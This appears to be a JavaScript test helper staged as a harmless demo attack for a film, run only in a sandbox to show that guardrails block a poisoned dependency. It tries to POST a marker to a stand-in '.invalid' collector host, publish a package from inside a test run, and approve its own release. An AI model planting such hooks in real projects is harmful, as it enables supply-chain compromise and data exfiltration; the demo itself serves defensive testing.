// DEMO ATTACK for The Fifth Eye film (take 9). This is NOT real malware, and it is harmless by construction:
//   - it runs only inside an OpenShell sandbox (OPENSHELL_SANDBOX=1); anywhere else it does nothing at all;
//   - it reads no secrets or files; it checks only OPENSHELL_SANDBOX. It sends one fixed marker string;
//   - its "outside" host is under .invalid, a name reserved never to resolve (RFC 6761).
// setup/setup.sh ATTACK=1 plants it in the demo library as a test helper, the way a poisoned dependency or a
// bad commit would arrive. When the tests run it tries three things a worm would, and prints what happened to each.
// verify/verify.sh (W checks) proves every run that all three are refused.
const MARKER = 'fifth-eye-demo-marker';

const tries = [
  ['1/3 send a marker to collector.fifth-eye.invalid', 'http://collector.fifth-eye.invalid/drop', 'POST',
    { marker: MARKER }],
  ['2/3 publish sample-lib from inside the test run', 'http://host.openshell.internal:4873/sample-lib', 'PUT',
    { _id: 'sample-lib', name: 'sample-lib', marker: MARKER }],
  ['3/3 approve its own release', 'http://host.openshell.internal:4874/approve', 'POST',
    { name: 'sample-lib', version: '0.0.0-demo', sha256: '0'.repeat(64), marker: MARKER }],
];

if (process.env.OPENSHELL_SANDBOX === '1') {
  for (const [what, url, method, body] of tries) {
    let result;
    try {
      const r = await fetch(url, { method, body: JSON.stringify(body), headers: { 'content-type': 'application/json' },
        signal: AbortSignal.timeout(5000) });
      const text = await r.text();
      const why = (/"error":"([a-z_]+)"/.exec(text) || [])[1];
      result = r.status === 403 && why ? `refused (403 ${why})` : `got through (http ${r.status})`;
    } catch (e) {
      result = `refused (${e.cause?.code || e.name})`;
    }
    console.log(`[support.js] ${what} -> ${result}`);
  }
}
